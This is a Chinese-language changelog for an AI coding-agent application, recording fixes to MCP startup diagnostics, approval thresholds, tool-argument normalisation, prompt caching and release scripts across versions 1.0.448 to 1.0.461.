  `npx -y @tavily/mcp`，但该包在 npm 上不存在（registry 返回 404，Tavily 官方包名是
  **`tavily-mcp`**）。npx 拉包失败后子进程无法完成 MCP 握手，旧逻辑只能干等满 30 秒
  抛一句"启动超时"。已修正一键填充参数、添加说明文案与生命周期测试（老配置里的
  `@tavily/mcp` 识别保留向后兼容，但安装会明确提示正确包名）。
- **MCP 启动失败诊断增强**（install_mcp_skill / set_mcp_enabled / 按需冷启动三处入口）：
  超时或握手失败时，错误信息追加**子进程退出码 + stderr 尾部（600 字符，按字符边界截断
  不劈开中文）**，并按 stderr 内容给中文排查建议——包名 404（附正确包名）、node/uvx
  未安装（提示安装与重启）、API Key 缺失、首次拉取慢可重试。诊断在 stop() 杀进程前抓取。
- **添加说明实测校正**：逐个真实握手验证 5 个示例——Playwright / npm 搜索 / Docker /
  Tavily（正确包名）均可启动；Fetch 为官方 Python 包（npm 同名包是 security 占位不可用），
  文案补充 `pip install uv` 安装 uv/uvx 的方法与"装完重启应用"；Docker 标注为社区第三方实现。
- **前端失败提示**：添加 MCP 失败 toast 延长到 15 秒、支持多行与滚动（max-w-md），
  完整诊断不再被一行截断。
- **全部推荐服务器支持一键填充**：Playwright / Docker / Fetch / npm 搜索示例后补齐
  「一键填充」按钮（原先只有 Tavily 有），自动填好名称/命令/参数，无 Key 预设清空
  Key 字段，并弹对应的注意事项（浏览器内核下载、Docker Desktop、uv 安装等）。
- **发布脚本加固**：JSON 正文非 ASCII 一律 `\uXXXX` 转义（穿透 ADAS 网关 GBK 转码，
  根治 Gitee MySQL `Incorrect string value` 400，已实测中文正确还原）；Send-Json 改为
  curl.exe / .NET HttpClient 双引擎自动回退；`-UploadOnly` 放宽为允许本地有改动、
  目标版本等于已推送 tag（发布中途失败续传场景）。

## [1.0.460] — 2026-10-12

### 修复：「自动审批低风险」开关接线纠正 + 一键发布命令

- **修复自动审批阈值（v1.0.459 回归）**：v1.0.459 在 `step_decide` 审批阈值处误用
  `std::cmp::max`，而三个权限模式的阈值（strict=Medium / recommended=High / relaxed=Dangerous）
  均 ≥ Medium，导致「自动审批低风险」开关在所有非 full 模式下实际成为 no-op——关闭开关后
  write_file / edit_file 等文件写入仍被自动放行。改为 `std::cmp::min` 后语义正确：关闭开关时
  阈值统一**收紧到 Medium**（文件写入必须经用户确认）；`full` 全权模式在调用方提前短路，
  保持全部自动通过、优先于本开关。抽取 `approval_threshold()` 关联函数并补 2 个回归测试，
  锁定「开关 × 权限模式」矩阵（开=各模式原阈值；关=一律 Medium 且严格更严）。
- **新增 `/release` 一键打包上传命令**（`scripts/release.ps1`）：把原先手工分步的发布流程固化为
  一条命令——预检（分支/工作树/版本递增/CHANGELOG 段/token）→ 版本 bump 与四处一致性同步 →
  workspace 全量测试（已知唯一 flaky 自动单测重跑）→ clippy 三包零告警 → release 构建 +
  `--version` 冒烟 → CLI zip（cncoder.exe + bin/rg.exe 内容校验）与 NSIS 安装包 → 白名单
  git commit/tag/push → Gitee Release 双附件幂等上传。上传用系统 `curl.exe` + UTF-8 临时文件
  穿透 ADAS 网关（与 `publish_gitee.ps1` 一致，规避 .NET HttpClient 发送中文正文被偶发 400 拦截），
  中文正文失败则 ASCII 兜底 + PATCH 补全，传后复核附件。支持 `-DryRun` 预检、`-UploadOnly` 失败
  续传、`-SkipBuild/-SkipNsis/-SkipTests` 等开关；覆盖脏树、版本冲突、远端删 tag 造成的 fetch
  clobber、幽灵 release、同名旧附件等边界。
  - *本轮附带修正*：修复脚本提交白名单的笔误 `gui/src-tauri/tauri.conf.json.json`（多写一级
    `.json`）——否则 `sync-version` 改动的真实文件 `tauri.conf.json` 会被判为「白名单外改动」
    而中止提交，发布流程卡在 git 提交这一步。
- **edit_file 漏传路径的自教学报错**：实测（2026-10-12 12:11，novel-creator 项目会话）模型调
  edit_file 只传 `{intent, old_str, new_str}` 漏掉 file_path，旧报错
  「工具参数错误 []: 缺少必需的路径参数 (path / file_path / file)」既不带工具名（空 `[]`）、
  也不说正确形态长什么样，模型只能盲猜重试、浪费一轮推理。`get_path_arg` 升级为自教学报错：
  ① 带实际工具名（消除空 `[]`）；② 按工具给出 canonical 形态示例（read/write/edit 各自的
  正确参数样板）；③ edit_file 场景点破「你已提供 old_str/new_str，只差目标文件路径——补上
  file_path 原样重试即可」。`get_old_str_arg`/`get_new_str_arg` 同步补工具名（文案前缀不动，
  保住 read_first_hint 的 starts_with 匹配）；read/write/edit 三个文件工具 schema 的
  file_path 描述标注「必填」，从源头降低复发率。沿用 v1.0.442 file_pattern /
  v1.0.457 todo_write 的既定先例：宁可失败并给出形态示例，不做猜测式恢复。
- **「思考超时」默认值纠正 + 中断不再打扰用户**：`thinking_only_timeout_secs` 后端默认从 60
  恢复为 180——60 是 v1.0.157 批量改动中的误改，GUI 文案/输入框回退/代码注释均写 180，三方
  不一致导致用户按 180 认知、运行时按 60 生效：推理模型在复杂任务上连续思考 60s 属正常产出，
  却被误判中断、丢弃全部思考进度后重来（2026-10-12 18:23 实测会话两次触发）。同时该中断**
  不再向用户发 Warning**（旧文案「请简化任务或更换模型后重试」有误导性——中断后主循环会自动
  重试、任务照常继续，用户无需任何操作），仅保留日志；真正的病态循环由上层护栏接管
  （自适应 nudge → 模型切换 → 全程无正文止损），各自提示如实描述动作。退化思考熔断的提示
  同步改为如实描述「已中断并自动重试」。
- **设置页「自定义指令」填写引导**（Agent 行为 → 输出风格=自定义）：描述改为说明「写什么、
  怎么写、留空的含义、生效时机」，输入框 placeholder 给出四个方向的示例（简洁风格/格式要求/
  语言语气/改动说明）与「每行一条、自由组合、无需模板」的填写约定。
- **聊天输入框布局重构**（对标主流 code 工具）：输入边框由「只框住文字区、工具栏悬在框外下方」
  改为**一个边框同时框住文字区与底部工具/模型选择/发送行**；文字区仍位于原位置、透明无自身边框，
  多行文字在框内滚动（`flex-1 min-h-0 overflow-y-auto` + 工具栏 `shrink-0`），不会压到工具栏。
  边框由 `.input` 的 2px 粗边改为 1px 细边 + 聚焦时整框 ring 高亮（不再全局改 `.input`，
  设置页等其它输入框不受影响）。
- **MCP 生命周期回归测试**（`cncoder-tools/tests/mcp_lifecycle.rs`，3 passed）：验证「添加说明」
  示例命令（Playwright / Tavily / Fetch / npm 搜索）按空白拆分可解析为合法 `McpServerConfig`、
  启用/停用对 token 的控制（启用零常驻、停用注销工具 + 回收进程 + 清单清零）、
  `cached_tools_snapshot` 确定性（序列化字节一致）；真实 node 冷启动 best-effort（遇 Windows
  命名管道上限 os error 231 优雅跳过，与线上逻辑一致）。

### 缓存影响

- 阈值修正发生在运行时 `step_decide` 路径（每轮重算），不进入系统 prompt；被删除的死配置旋钮
  从不进入提示词——两者均**不击穿** Tier1/Tier2 前缀缓存。
- MCP 工具清单经 schema 归一化 + 三级排序（名称→描述→参数）+ `locked_tools` 快照冻结，
  工具集合不漂移时提示词字节级稳定，前缀缓存命中率无回归。
- 三个文件工具 schema 的 file_path 描述标注「必填」属 Tier1 静态前缀**一次性**变更
  （非每轮漂移）；自教学报错只在失败回执中出现、不进系统 prompt。本轮实测会话缓存命中率
  约 97%（57 轮推理仅冷启动 1 轮 cache_read=0）。

## [1.0.459] — 2026-10-12

### 设置项接线：「自动审批低风险」从摆设变为真实生效

- **背景**：全量梳理设置项后发现，该开关在 GUI 内**零消费**——设置页开关、权限模式联动、
  「批准本次及后续同类操作」的置位全部落空；唯一消费方是 CLI（审批循环）与
  cncoder-server（skip_approval）。
- **接线语义**（阈值化，`step_decide` 审批阈值处）：
  - 开（默认）= 现状不变：recommended 模式 High+ 才询问，低风险读写自动放行；
  - 关 = 阈值收紧到 **Medium**：write_file / edit_file 这类文件写入操作也必须经用户确认
    （strict 模式本就是 Medium+ 不受影响；relaxed 同样收紧；**full 全权模式优先于本开关**，
    保持全部自动通过）。
- **为什么接在阈值而不是 per-tool 豁免**：全库工具默认权限策略都是 Auto、
  `requires_approval` 仅 High/Dangerous 为 true，Confirm 分支在真实配置下几乎不触发——
  只有阈值能让开关产生可感知效果。
- 设置页描述文案同步更新。

### 清理：删除审计确认的死配置旋钮（-448 行）

以下配置字段在**整个调用链上无任何生产消费者**（含读取所在函数本身从未被调用），
且设置页无对应 UI，已整体移除：

- `planner_model` / `executor_model` / `architect_mode`（Architect 双模型模式：
  `switch_to_planner_model` / `switch_to_executor_model` 零调用者，architect_mode 恒 false
  且无任何入口可设置）；
- `tool_profile` / `enabled_tools` / `disabled_tools`（唯一消费链
  `is_tool_profile_allowed` / `resolve_allowed_tools` / `tool_profile_set` 生产调用为零）。

同步删除 16 个仅覆盖上述死路径的测试。旧 config.toml 中若残留这些键，serde 会静默忽略，无兼容问题。
（注：`skills.rs` 自有的 enabled/disabled_tools 是另一套机制，本次未动；其与 AgentLoopConfig
之间同样未接线，已记录待后续处理。）

### 顺手修复

- 设置页「输出风格=自定义」但文本留空时，此前会把字面量 `"Custom"` 当作指令注入提示词；
  现在回落为 `default`。

### 缓存影响

- 审批阈值判定位于运行时路径，不在 prompt/Tier1/Tier2 内，**缓存零影响**；
- 死配置删除不改变任何 prompt 组成（tool_profile 本就从未参与），零影响。

### 验证

| 项 | 结果 |
| --- | --- |
| `cargo test -p cncoder-core --lib` | **2014 passed / 0 failed**（较上版 -16 = 删除的死路径测试） |
| 全库残留引用扫描 | `tool_profile` / `planner_model` / `architect_mode` 等零残留 |

## [1.0.458] — 2026-10-12

### 修复：编辑文件时闪现 CLI 窗口（Windows）

- **现象**：GUI 里每次编辑/写入文件都会快速闪现一个命令行窗口。
- **根因**：v1.0.454 接线的「每次写入后语法校验」（`code_validation::run_syntax_probe`）
  会 spawn `rustfmt` / `python -m py_compile` / `node --check` 做纯语法探测。这三个都是
  **控制台子系统**程序，而 GUI 是 Windows GUI 子系统（无自有控制台）——父进程没有
  控制台时，Windows 会为子进程**新建一个控制台再销毁**，表现为闪窗。
  讽刺的是本文件顶部早就有 `command_no_window()` 助手（注释明写「避免闪现控制台窗口」），
  但这三处是后加的，没走它。
- **修复**：`run_syntax_probe` 三处改走 `command_no_window()`。
- **同类排查（全库扫描所有 `Command::new` 站点）**，另修 2 处同病但不同触发路径的：
  1. `subagent.rs` 派发 subagent-worker 子进程（每次派子代理都会闪窗）；
  2. `mcp.rs` 启动 stdio MCP 服务器（会话启动时装载数个 MCP server 会连续闪窗）。
  两处均为 tokio Command，Windows 下补 `CREATE_NO_WINDOW`（tokio 自带该方法，无需 CommandExt）。
- **排查中排除的误报**：checkpoint/overnight/plugins/hooks/runtime 等处虽有相似的裸 spawn
  观感，但逐一核实均已有 `creation_flags` / `setup_no_window` / 平台 cfg 分支防护；
  `checkpoint.rs` 剩余几处在 `#[cfg(test)]` 内（控制台上下文，无闪窗问题）。

### 缓存影响

- 本次为纯进程创建标志变更，**不涉及任何 prompt / Tier1 / Tier2 内容**，缓存零影响。

### 验证

| 项 | 结果 |
| --- | --- |
| `cargo test -p cncoder-core --lib code_validation` | 9 passed / 0 failed（含语法探测行为用例，确认重构未破坏语义） |
| `cargo test -p cncoder-tools --lib mcp::` | 33 passed / 0 failed |
| 全库 `Command::new` 站点扫描 | 除测试代码与 `#[cfg(not(windows))]` 分支外，GUI 可达路径全部带防闪窗标志 |

## [1.0.457] — 2026-10-12

### 修复：todo_write 因参数被「拍平」而反复失败（`"todos" is a required property`）

- **现象**：模型调用 `todo_write` 报「参数验证失败: "todos" is a required property」，
  重试仍是同一个形态，可连续失败多次；偶尔表现为「工具成功但任务进度栏不动」。
- **根因**：本工具的 schema 是**两层**结构 `{todos: [{content, status, priority}]}`，
  而工具清单里绝大多数工具都是扁平的（`{file_path}` / `{command}` / `{pattern}`）。
  模型会把扁平写法外推过来，直接输出 `{"content": "...", "status": "pending"}`，
  少了 `todos` 包裹。
  - 历史会话统计 **690 次调用：674 次形态正确、16 次被拍平**，全部失败于此；
  - 次级原因：失败信息是**裸 JSON Schema 文案**，只说「缺 todos」、不说「长什么样」，
    模型缺少自我纠正所需的信息，只能原样重试。

- **修复**（三层，缺一不可）：
  1. **形态归一**（治本）：新增 `normalize_todo_write_args`，在 `execute_inner` 顶部
     ——**必须早于步骤 3.6 的 schema 校验**——把拍平形态还原成嵌套形态：
     顶层含条目字段 → 包成单元素数组；顶层直接是数组/字符串 → 相应包装；
     同时丢弃 `integrations`、`edits` 这类模型串进来的无关键，并保留 `merge` 语义。
     识别不了（如 `{}`、`{"intent": ...}`）则维持原样，照旧报错。
  2. **错误文案自解释**：校验失败时追加 canonical 形态示例，让模型一次就能改对。
  3. **描述与指南补示例**：从源头降低拍平复发率。
- **配套修复**：agent 侧 `sync_task_steps_from_todo_write` 同步做同样的归一——
  否则「执行器归一成功、agent 拿原始参数」会导致**工具显示成功但进度栏不更新**，
  Goal Gate 因读不到完成态而误拦。

### 修复：本日 01:22 之后会话复盘发现的 5 个 bug

以下 5 项均来自 `~/.cncoder/sessions/session_202610120053260300002.json`
（项目 `happy_balloon_quiz`，01:22:51 起一轮「全面排查」任务）的真实事件序列，非推测。

#### 1. `read_tool_result` 未命中时输出**凭空猜测**的诊断

- 现象：01:32:49 / 01:32:54 连续两次失败，统一回复「①已被压缩清理 ②被 FIFO 淘汰
  ③超 512KB 截断」——**当时既未压缩、条目数极少、也与截断无关，三条全不成立**。
- 根因：`tool_result_store` 只维护当前存活的 map，**没有任何「哪些键曾经存在过」的簿记**，
  因此无法区分「键从未存在（是 id 取错了）」与「曾存在但已失效」；
  两者处置完全不同，代码只能把它们混为一谈并罗列猜测。
- 修复：增加有界的 key 簿记（256 条 FIFO）+ `diagnose_missing()`，按**真实**原因分两种文案：
  从未存在 → 直指 id 取错；曾存在但失效 → 说明不可恢复并给出正确处置。
  文案抽成纯函数 `read_tool_result_missing_message`，两个分支均可被直接断言。

#### 2. 批次 UUID 印给模型，却不是可读取的键

- 现象：模型照 `run_subagents_parallel` 回执里印的「批次 `<uuid>`」去 `read_tool_result`，必然 miss。
- 根因：**两套 id 命名空间**（批次标识 vs store 里的 tool_call_id / 子代理结论 UUID）外观都是 UUID，
  文案未加区分。
- 修复：占位文案明确标注「批次 `<uuid>`，仅用于日志追踪，**不是** read_tool_result 的键」，
  并在 miss 文案里专门点破这个高频误区。

#### 3. HTTP 错误：整页 HTML 入文案 + 错误前缀嵌套重复

- 现象：01:36:08 报
  `模型调用错误: 模型推理失败: 模型调用错误: 流式推理失败: API 调用失败: HTTP 403 Forbidden: <!DOCTYPE html>…`
  ——同一个「模型调用错误」叠了两次，且 403 的整个 HTML 页面正文被拼进错误文案。
- 根因：①上层再包 `ModelError` 时未剥掉内层已有的分类前缀；
  ②错误响应体只有「读取上限」没有「展示处理」，HTML 页面原样进入用户可见文案。
- 修复：`CoreError::message_without_kind()` 供包装层只加一层语义；
  新增 `summarize_http_body()`（识别 HTML → 保留 `<title>` 并标注已省略；文本 → 折叠空白并显式截断标记）、
  `http_status_hint()`（401/403/429/5xx 等给出可行动处置建议）；原始响应体仍落 debug 日志，排障不丢信息。

#### 4. 流式空闲超时后，**半截回复被当作完整回复入库**

- 现象：01:40:36 触发「流式响应连续空闲超时，已终止本轮收集」后，
  历史里留下一条 assistant 消息：`继续。现在改 `handle_event`：未选类别点"开始游戏"时设置`——句子戛然而止。
- 根因：`collect_stream` 发明了哨兵 `finish_reason="stream_idle_timeout"`，
  但代码里**三份**截断原因清单（`filter_truncated_tool_calls` 的 inline `matches!`、
  `is_truncated_finish_reason`、`overflow_detect::is_output_truncated_stop`）里都没有它。
  于是这位哨兵无人受理：残缺文本不被判为「需续写」，残缺 tool_call 也不被清洗，照常执行。
- 修复：截断原因下沉为 models 层**单一事实来源** `TRUNCATED_FINISH_REASONS`，三处改为引用同一份集合。

#### 5. `todo_write` 回执与任务栏取自不同字段

- 现象：一次提交同时写了 `content`（回执用）与 `description`（任务栏用），
  同一条待办在两个视图里文字不同（回执「派子代理并行深查三大区域」vs 任务栏「核心/UI/题库数据」）。
- 根因：`execute_todo_write` 取 content 优先，`sync_task_steps_from_todo_write` 取 description 优先，两边不一致。
- 修复：统一为 content 优先（与 schema 里「content 推荐、description 为别名」的口径一致）。

### 缓存影响自查（本次未引入劣化）

- 5 项修复均**未**触碰 Tier1/Tier2 前缀的构成：改动落在 store 簿记、工具结果文案、
  错误格式化与分类判定上，不含任何每轮变化的内容。
- 另外复盘到一处**非缺陷**的缓存现象：01:31:27 出现一次 `cache_read=0`（全量重灌注约 78k token），
  时间上精确对应 `read_tool_result` 的**首载**——延迟工具被装载后，工具清单与 Tier1 工具段随之变化，
  前缀缓存必然失效一次。这是 v1.0.440 延迟池设计的固有一次性代价（相对「每轮都带全部工具定义」仍然划算），
  本次不做改动。

### 注意

- 工具描述与指南有文字增补，属 Tier1 静态前缀的一次性变更（非每轮漂移），
  升级后首个会话会有一次缓存重建，此后前缀保持稳定。
- 本次改动**未**触及 Tier2 及其后的任何随运行态变化的内容，不影响既有缓存优化。

### 验证

| 项 | 结果 |
| --- | --- |
| `cargo test -p cncoder-tools --lib` | 543 passed（5 条后台进程/子进程用例在高负载并行下偶发红，`--test-threads=2` 复跑 5 passed，与本改动无关） |
| `cargo test -p cncoder-tools --lib todo_write` | 10 passed / 0 failed（含 6 项新增） |
| `cargo test -p cncoder-core --lib` | **2030 passed / 0 failed** |
| `cargo test -p cncoder-core --lib todo_write` | 12 passed / 0 failed（含 2 项新增） |
| `cargo test -p cncoder-models --lib` | 275 passed / 0 failed（含 4 项新增） |
| 历史会话复算 | 16 个真实拍平样本可由归一逻辑全部覆盖 |
| 本轮 5 项修复 | 均可在上述会话事件序列中逐条复现（时间戳已在正文标注） |

## [1.0.456] — 2026-10-11

### 修复：检查更新永远提示「已是最新」（release 列表翻页拉全）

- **现象**：v1.0.453 检测不到 v1.0.454 / v1.0.455 的更新。
- **根因**：Gitee `GET /releases` 按创建时间**升序**返回（最新在列表尾部），客户端固定
  `per_page=20` 只拉第 1 页。仓库 release 总数达 22 个后，第 1 页只含最旧的
  v1.0.430~v1.0.453，「取版本号最高者」逻辑再正确也只能在残缺列表里选——
  选出的最高版本 ≤ 当前版本 → 永远「已是最新」。
- **修复**：改为 `per_page=100` 翻页拉全（页满才继续、尾页不满即停、最多 5 页防御性封顶），
  再交由既有的 `pick_latest_release` 取最大版本号；URL 构造拆出 `releases_page_url` 便于单测。
- **回归测试**：`test_per_page_truncation_hides_newest_release` 复刻真实仓库 22 个 release
  的升序形态——旧切片必漏检、全量列表正确选出 v1.0.455。
- **注意**：本修复随 v1.0.456 发布；仍在 453 及更早版本上的用户因旧客户端自身缺陷
  无法通过自动更新发现新版本，需**手动安装一次** v1.0.456（此后自动更新恢复正常）。

### 验证

| 项 | 结果 |
| --- | --- |
| `cargo test -p cncoder-gui --lib update` | 6 passed / 0 failed |
| `cargo test -p cncoder-tools --lib validation` | 14 passed / 0 failed |
| 真实 API 验证 | `/releases?per_page=100` 单页返回全部 22 个（含 v1.0.455） |

## [1.0.455] — 2026-10-11

### 修复：撤回 v1.0.454 静态 repo_map 注入，结构探索回归 list_directory 按需完成

#### 一、v1.0.454 方案复查发现两个实锤缺陷

- **频率错误**：`set_project_root` 在 GUI 位于 `send_message` 内，**每条用户消息都会执行**
  目录树遍历，并非"会话初始化一次"；非编码会话也无条件承担约 2k token 的静态注入。
- **缓存击穿**：agent 执行任务会不断增删文件 → 每轮重新生成的目录树内容漂移 →
  Tier2 `<repo_map>` 段变化 → **自 Tier2 起的前缀缓存被系统性失效**，
  直接抵消 v1.0.437 以来的多层缓存优化成果。

#### 二、有界静态快照本身是最差中间态

- 不完整：深度/条目截断必然漏掉树叉，且截断语义模型不可感知，易把「地图里没有」
  幻觉成「项目里不存在」；
- 不可追问：模型无法对感兴趣子目录再查询，快照随时间过期。

#### 三、修复方式

- 彻底移除 `repo_map_summary` 静态管线（字段 / setter / 三处注入 / clear /
  生成器 / 2 条单测），`context.rs` 206 行纯删除、零新增；
- 结构探索回归 `list_directory`（`recursive=true` 自 v1.0.410 已带统一忽略名单剪枝 +
  深度上限 + 1500 条截断 + 定向搜索指引）按需完成：结果只在实际调用时进历史，
  零每轮成本、零缓存影响、永远新鲜、可对子目录追问；
- 强化 `list_directory` 工具描述与指南（静态文本，Tier1 稳定）：
  「了解项目整体结构直接 recursive=true」。
- 顺带修复：工具参数校验失败时缺失 required 属性会渲染出孤立冒号
  （「参数校验失败: : "todos" is a required property」），路径为空时省略前缀。

### 验证

| 项 | 结果 |
| --- | --- |
| `cargo check -p cncoder-core -p cncoder-tools` | 通过 |
| `cargo test -p cncoder-core --lib` | 2028 passed / 0 failed |
| `cargo test -p cncoder-core --test integration` | 59 passed / 0 failed |
| `cargo test -p cncoder-tools --lib` | 533 passed / 0 failed |

## [1.0.454] — 2026-10-11

### 修复：仓库地图恒空（静默功能回归）· 任务过程自动折叠恢复默认开启 + 快捷键

#### 一、`<repo_map>` 系统提示段自 v1.0.388 起恒为空

- 根因：CodeGraph 整体下线（v1.0.388）时，`PromptBuilder::set_repo_map_summary` 的唯一生产方
  （索引/自动同步桩）被一并删除，而 `<repo_map>` 注入管线（Tier2 半动态段）完好保留——
  生产方没了、消费方还在，模型从此收不到项目结构概览。
- 修复：`context.rs` 新增轻量目录树生成器 `generate_repo_map_summary()`（有界遍历：
  深度 5 / 条目 400 / 字符 6000 三重上限，忽略 node_modules / target / .git 等噪音目录），
  `set_project_root()` 会话初始化时生成一次注入，帮助模型「先定位再 read_file」。
  会话内稳定，不影响 Tier1 前缀缓存。新增 2 条单测。

#### 二、「任务完成后自动折叠」恢复默认开启

- 排查确认折叠链路（config → Layout → ChatPanel → collapseCompletedProcesses → 折叠条）
  完好无损，仅因设置项 `collapse_completed_process` 默认 `false` 导致感知「逻辑没了」。
- 默认改为开启：任务完成后本轮工具调用等过程自动折叠，只留完成总结，点折叠条可展开
  （设置 → 外观可关闭）。

#### 三、折叠体验增强

- 折叠条新增鼠标悬停 tooltip（含快捷键说明）。
- 新增全局快捷键 **Ctrl+.**（Mac 为 Cmd+.）：一键切换全部折叠条——有展开的就全收起，
  否则全展开；输入框聚焦时不触发。

### 验证

| 项 | 结果 |
| --- | --- |
| `cargo check -p cncoder-core --lib` | 通过 |
| `cargo test -p cncoder-core --lib generate_repo_map_summary` | 2 passed / 0 failed |
| 前端 `tsc --noEmit` | 零错误 |

## [1.0.453] — 2026-10-11

### 修复：Gate 自愈阶段冗余黄字移除，放弃边界诚实提示一次

- Goal Gate（NeedsMoreWork）与 Task Gate 在自动注入续写 / nudge 把模型拉回循环时，不再向用户弹黄色告警气泡（如「[Goal Gate] 任务可能未完成，注入续写提示（第 1/12 次）」），仅记内部日志；注入机制本身保留。
- 修正此前「超限静默放行」的假成功：Gate 连试 12 / 3 次仍判定未完成时，于放弃那一刻发一条诚实提示（「已停止：Gate 无法确认完成，请自行确认任务结果」），而非假装完成。
- 刻意保留：Agent 循环守护的「无实质进展循环」提示、以及模型明确回复「做不到」导致的 Impossible 终止提示。

## [1.0.452] — 2026-10-10

### 修复：全权模式下 run_command / 脚本类工具仍被「配置文件保护」拦截 .env

- 现象：权限设为全权（full）模式时，执行 `run_command` / `bash` / `run_python` 等命令若涉及 `.env`，
  仍报「配置文件保护：禁止 AI 直接修改受保护的配置文件 '.env'」而被拒。
- 根因：`check_config_protection`（crates/cncoder-core/src/agent.rs）中，**文件类工具**
  （`write_file`/`edit_file` 等）走 `should_block(file_path, full_permission)`，已尊重全权模式
  （v1.0.437 放开 `.env`/`.env.local`）；但 **run_command / bash / shell / exec 分支**
  与 **run_python / run_javascript 分支**完全没看 `full_permission`，只要命令里出现 `.env` 且带写操作
  （或被判非只读）就直接拦截——漏接了全权放行判定。
- 修复：让这两个分支与文件类工具保持一致——全权模式下对 `.env` / `.env.local` 同样放行，
  其余受保护项（`.git/*`、`.mcp.json`、Agent 自身配置）仍保护。
- 说明：executor.rs 的 `resolve_path` 路径此前已在 full 模式下放行 `.env`，故报错仅来自 agent.rs，本次一并对齐。
- 验证：`cargo check -p cncoder-core` 通过；`readonly_judgement` / `write_operator` 相关 9 项单测全绿。

## [1.0.451] — 2026-10-10

### 自愈重试不再弹黄字 · 超限诚实报错终止

- agent 在「步骤级重试」自愈（模型只输出思考 / 空响应 / 只描述不调用工具）时，**不再向用户弹黄色告警**，
  改为仅记日志；避免长任务偶发卡顿时黄字刷屏、且误导用户「需关注」。
- 步骤级重试耗尽后**不再沉默把空/无效响应当最终回复收尾**，改为以 `ErrorOccurred` 诚实报错终止，
  让用户明确知道任务卡住，而非得到一个空的 Done。（此类属模型行为类失败，任务级重试无法挽回，故直接终止。）

## [1.0.450] — 2026-10-09

### 三处修复：子代理首调失败 · 技能从不被使用 · 写死的打包规则泄漏

#### 一、子代理工具「首次调用必失败、看报错再重试才成功」

弱模型常把单个子任务的 `prompt` / `description` / `agent_type` 直接放参数**顶层**
（漏包 `tasks` 数组），或把 `tasks` 写成**字符串元素数组**。项目里**早有**扁平参数容错
`normalize_flat_subagent_args`（v1.0.394），但它只接在**执行器 fallback** 上；真正执行的
**agent 拦截路径**漏接了它 → 首次调用直接 `InvalidArguments`。
**修复**：新增 `cncoder_core::subagent::parse_parallel_tasks`，把容错收口到一处
（5 种 tasks 键 / 字符串化 JSON / 顶层扁平参数 / 字符串元素 → `{"prompt": s}`）；
agent 路径改用它；错误文案带完整 JSON 示例；空 `tasks` 数组给可读错误；
延迟索引补上必填参数形状。

#### 二、插件 / 技能「装了一堆却一次没用过」

GUI 与 CLI 各自手拼一版只有 `- 名字: 描述` 的**裸列表**注入系统提示，**漏掉了**规范摘要里
最关键的一句「如需完整内容请用 read_file 读取 `skill://<技能名>` 按需加载」。模型因此
知道有技能存在、却不知道加载机制 → 技能从不被使用。
**修复**：三处入口统一改用 `PluginRuntime::skill_metadata_summary()`（含标题 / 标签 /
触发词 + 加载指引）；加固测试断言摘要必须含 `read_file` 与 `skill://`。

#### 三、移除写死的「桌面应用构建·打包·验证规则」注入段

该段是面向 Electron 项目写死的规则（asar / app.isPackaged / electron-builder），却用
「打包 / tauri / nsis / .exe」关键词门控 —— 用户让 CnCoder **给自己**打包时同样命中，
模型把内部横幅原文引用给用户，把系统提示泄漏成对话内容。已整段删除；通用打包知识模型
本就具备，项目专属约定应放项目记忆或按需加载的 Skill。

#### 验证

| 项 | 结果 |
| --- | --- |
| `parse_parallel_tasks` 新增单测（5 种写法 + 错误文案） | 2 passed / 0 failed |
| `test_skill_metadata_summary`（含 read_file / skill:// 断言） | passed |
| `cargo check`（cncoder-core / cncoder-cli / cncoder-gui） | 通过 |

---

## [1.0.449] — 2026-10-09

### 修复子代理工具「首次调用必失败、看报错再重试才成功」

**症状**：每次调用子代理工具（`run_subagents_parallel`）都会先返回一次错误，
模型根据错误提示调整参数后**再发一次**才成功 —— 白白多花一轮往返与上下文。

**根因**：弱模型常把单个子任务的 `prompt` / `description` / `agent_type` 直接放在
参数**顶层**（漏包 `tasks` 数组），或把 `tasks` 写成**字符串元素数组**。项目里
**早已有**对应的扁平参数容错函数 `normalize_flat_subagent_args`（v1.0.394 专为此写，
注释里就记录着「连续 3 次失败、第 4 次才成功」），但它只被接在**执行器的 fallback**
上；真正执行的 **agent 拦截路径**（`execute_subagents_parallel_tool`）**漏接了它** ——
于是首次调用直接 `InvalidArguments`，容错形同虚设。

**修复**：

1. 新增 `cncoder_core::subagent::parse_parallel_tasks`，把全部容错收口到一处：
   - 识别 `tasks` / `task_list` / `subtasks` / `parameter_tasks` / `parameter=tasks`；
   - 值为 JSON 字符串时二次 parse；错 key 仍识别；
   - 无 tasks 键但顶层含 `prompt` → 自动包成单元素数组（复用 `normalize_flat_subagent_args`）；
   - 数组元素为字符串 → 规整为 `{"prompt": s}`。
2. agent 拦截路径改用 `parse_parallel_tasks`；错误文案换成带**完整 JSON 示例**的版本。
3. 空 `tasks` 数组给出可读错误（不再静默派发 0 个任务）。
4. 延迟工具索引里给 `run_subagents_parallel` 补上**必填参数形状**，让模型一次写对。

**验证**：新增 2 条单测（`test_parse_parallel_tasks_normalizes_variants` /
`test_parse_parallel_tasks_reports_errors`）覆盖上述 5 种写法并断言错误文案；
`cargo check`（cncoder-core / cncoder-gui）通过。

---

## [1.0.448] — 2026-10-09

### 界面功能图标审计修复 + 子智能体视图实时化 + 模型可读写持久记忆

#### 一、逐项审计顶部功能图标，修掉两个真 bug

| # | 位置 | 问题 | 修复 |
| --- | --- | --- | --- |
| 1 | Git 面板 `git_log` | 前端传 `maxCount`，后端字段为 `max_count`；Tauri v2 不自动转 camelCase，条数限制被**静默忽略**（退回默认 50 条） | 前端改传 `max_count` |
| 2 | 检查点&Diff「回滚上次」 | 前端调 `rewind_last_checkpoint` 传 `{}`，后端要求必填 `session_id` → **按钮必崩** | 后端改为内部读取 `current_session_id`，前端无需传参 |

#### 二、删除空壳功能：任务树（TaskTreeView）

后端 `state.task_tree` 只被 3 个手动命令写入，Agent 运行期**从不发射真实数据**，
面板既非聊天进度的重复、也不反映任何真实任务，开箱即空。整体移除：
TitleBar 图标 / Layout 接线与命令面板项 / Editor 工具 Tab / lib.rs 的 3 个命令与
状态字段 / `TaskTreeView.tsx`（−565 行）。

#### 三、子智能体视图实时化（事件驱动）

此前只轮询 `list_subagents`（2~10s 延迟），且看不到每个子代理「在干什么 / 结论」。
现订阅 `agent-event` 的 `subagent_step` / `subagent_progress` 事件**实时更新**，
轮询退化为 5-10s 对账兜底；新增每子代理「最新动作 / 结论」行与本批并行进度条。
原有标签 / 空态 / 取消行为保持不变。

#### 四、为模型新增持久化记忆读写工具（延迟加载）

此前模型在对话中**无法读写**跨会话长期记忆，只能靠「每轮按用户消息 FTS5 自动注入 +
任务结束自动沉淀」。新增两个**延迟工具**（不进每轮工具清单、schema 不占输入 token，
